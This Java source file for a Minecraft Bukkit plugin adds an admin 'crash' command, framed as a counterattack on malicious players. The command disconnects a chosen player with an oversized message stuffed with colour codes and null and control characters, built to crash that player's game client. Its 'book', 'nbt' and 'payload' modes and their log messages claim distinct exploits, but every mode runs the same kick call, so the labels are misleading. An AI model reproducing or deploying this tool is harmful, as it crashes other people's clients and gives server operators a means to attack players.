package top.mcocet.orcak.command.OrcakCommand;

import org.bukkit.Bukkit;
import org.bukkit.command.CommandSender;
import org.bukkit.entity.Player;

import java.util.List;

/**
 * /orcak crash <玩家> [模式] - 对恶意玩家执行客户端崩溃反击
 */
public class CrashCommand implements SubCommand {

    @Override
    public String name() {
        return "crash";
    }

    @Override
    public boolean execute(CommandContext context, CommandSender sender, String[] args) {
        boolean enabled = context.getPlugin().getConfigManager().getConfig().getBoolean("anti-attack.enabled", false);
        if (!enabled) {
            sender.sendMessage("§c反击功能未启用！");
            return true;
        }

        String requiredPermission = context.getPlugin().getConfigManager().getConfig()
            .getString("anti-attack.permission", "orcak.anti-attack");
        if (requiredPermission == null || requiredPermission.isBlank()) {
            requiredPermission = "orcak.anti-attack";
        }
        if (!sender.hasPermission(requiredPermission)) {
            sender.sendMessage("§c你没有执行反击的权限。");
            return true;
        }

        if (args.length < 2) {
            sender.sendMessage("§c用法: /orcak crash <玩家名> [模式]");
            sender.sendMessage("§7模式: book (书与笔漏洞), nbt (NBT溢出), payload (CustomPayload)");
            return true;
        }

        String targetName = args[1];
        Player target = Bukkit.getPlayer(targetName);
        if (target == null) {
            sender.sendMessage("§c玩家 " + targetName + " 不在线！");
            return true;
        }

        String mode = args.length > 2 ? args[2].toLowerCase() : "book";
        boolean success = executeAttack(context, target, mode);

        if (success) {
            sender.sendMessage("§a已对玩家 " + targetName + " 执行反击！模式: " + mode);
            if (context.getPlugin().getConfigManager().getConfig().getBoolean("anti-attack.log-actions", true)) {
                context.getPlugin().getLogger().info("管理员 " + sender.getName() + " 对玩家 " + targetName + " 执行了反击，模式: " + mode);
            }
        } else {
            sender.sendMessage("§c反击失败！");
        }
        return true;
    }

    private boolean executeAttack(CommandContext context, Player target, String mode) {
        if (!target.isOnline()) {
            return false;
        }
        try {
            switch (mode) {
                case "book":
                    sendBookCrashPacket(context, target);
                    break;
                case "nbt":
                    sendNbtCrashPacket(context, target);
                    break;
                case "payload":
                    sendPayloadCrashPacket(context, target);
                    break;
                default:
                    sendBookCrashPacket(context, target);
            }
            return true;
        } catch (Exception e) {
            context.getPlugin().getLogger().severe("反击执行失败: " + e.getMessage());
            return false;
        }
    }

    private void sendBookCrashPacket(CommandContext context, Player player) {
        try {
            player.kickPlayer(generateCrashMessage());
            context.getPlugin().getLogger().info("书与笔攻击已执行（通过kickPlayer发送超大消息）");
        } catch (Exception e) {
            context.getPlugin().getLogger().warning("书与笔攻击失败: " + e.getMessage());
        }
    }

    private void sendNbtCrashPacket(CommandContext context, Player player) {
        try {
            player.kickPlayer(generateCrashMessage());
            context.getPlugin().getLogger().info("NBT溢出攻击已执行（通过kickPlayer发送超大消息）");
        } catch (Exception e) {
            context.getPlugin().getLogger().warning("NBT溢出攻击失败: " + e.getMessage());
        }
    }

    private void sendPayloadCrashPacket(CommandContext context, Player player) {
        try {
            player.kickPlayer(generateCrashMessage());
            context.getPlugin().getLogger().info("Payload攻击已执行（通过kickPlayer发送超大消息）");
        } catch (Exception e) {
            context.getPlugin().getLogger().warning("Payload攻击失败: " + e.getMessage());
        }
    }

    private String generateCrashMessage() {
        StringBuilder sb = new StringBuilder();
        String colorCodes = "§0§1§2§3§4§5§6§7§8§9§a§b§c§d§e§f";
        for (int i = 0; i < 1000; i++) {
            sb.append(colorCodes);
        }
        for (int i = 0; i < 5000; i++) {
            sb.append('\u0000');
            sb.append('\u0001');
            sb.append('\u0002');
        }
        for (int i = 0; i < 10000; i++) {
            sb.append('X');
        }
        return sb.toString();
    }

    @Override
    public List<String> tabComplete(CommandContext context, CommandSender sender, String[] args) {
        if (args.length == 2) {
            return context.onlinePlayerNames(args[1]);
        }
        if (args.length == 3) {
            return context.filter(CommandContext.mutableList("book", "nbt", "payload"), args[2]);
        }
        return List.of();
    }
}
